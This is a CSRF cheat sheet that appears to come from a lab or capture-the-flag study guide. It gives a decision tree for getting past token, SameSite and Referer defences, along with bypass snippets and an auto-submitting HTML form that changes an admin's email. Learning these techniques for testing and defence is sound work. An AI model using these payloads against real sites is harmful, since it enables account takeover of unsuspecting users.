# Cross-Site Request Forgery (CSRF)

[← Back to index](../README.md) · Stage 2 (force an admin action)

If a state-changing request (change email/password) can be forged, you host a page that makes the admin's browser perform it.

> **The one rule:** Read the defense before writing the exploit. The flaw is almost always in *how* the token / SameSite / Referer check is implemented — not its absence. Find that flaw, and the exploit writes itself.

## Decision tree

```mermaid
flowchart TD
  A["State-change request"] --> B{"CSRF defense?"}
  B -->|none| NO["Plain auto-submit form"]
  B -->|token| T{"Token flaw?"}
  T -->|not tied to session| T1["Use your own valid token"]
  T -->|in a cookie| T2["Cookie injection sets both"]
  T -->|only checked if present| T3["Drop the token param"]
  T -->|method-dependent| T4["Switch POST to GET"]
  B -->|SameSite| S["SameSite bypass"]
  B -->|Referer| R["Referer bypass"]
  NO --> WIN["Admin performs the action"]
  T1 --> WIN
  T2 --> WIN
  T3 --> WIN
  T4 --> WIN
  S --> WIN
  R --> WIN
```

## 1. Token flaws

```text
Not tied to session       ->  include your own valid token in the form
Validated only if present ->  omit the csrf field entirely
Duplicated in a cookie    ->  cookie-inject a value you control + matching form field
Method-dependent          ->  GET /my-account/change-email?email=you@EXPLOIT
```

## 2. SameSite bypasses

```text
Lax (default)  ->  still sent on top-level GET navigation; if the action accepts GET, navigate to it
Strict         ->  issue the request from a sibling/same-site subdomain (XSS or open redirect there)
```

## 3. Referer bypasses

```html
<meta name="referrer" content="no-referrer">      <!-- validated only if present -->
https://EXPLOIT/csrf?https://TARGET               <!-- naive substring check -->
<!-- or history.pushState to spoof the path -->
```

## 4. Deliver the exploit

```html
<form action="https://TARGET/my-account/change-email" method="POST">
 <input name="email" value="you@EXPLOIT">
 <input name="csrf" value="...">   <!-- include only if needed -->
</form>
<script>document.forms[0].submit()</script>
<!-- host on exploit server -> "Deliver to victim" -->
```

## Troubleshooting

- **Token rejected** → test each flaw: remove it, reuse yours, swap method.
- **Cookie not set** → need a cookie-injection primitive (header/CRLF injection in a reflected cookie).
- **SameSite blocks POST** → switch to a GET-capable version.
- **Form won't auto-submit** → match the body `enctype`, or use fetch with credentials.
- **JSON endpoint** → try `text/plain` enctype, or find a form-encoded alternative.
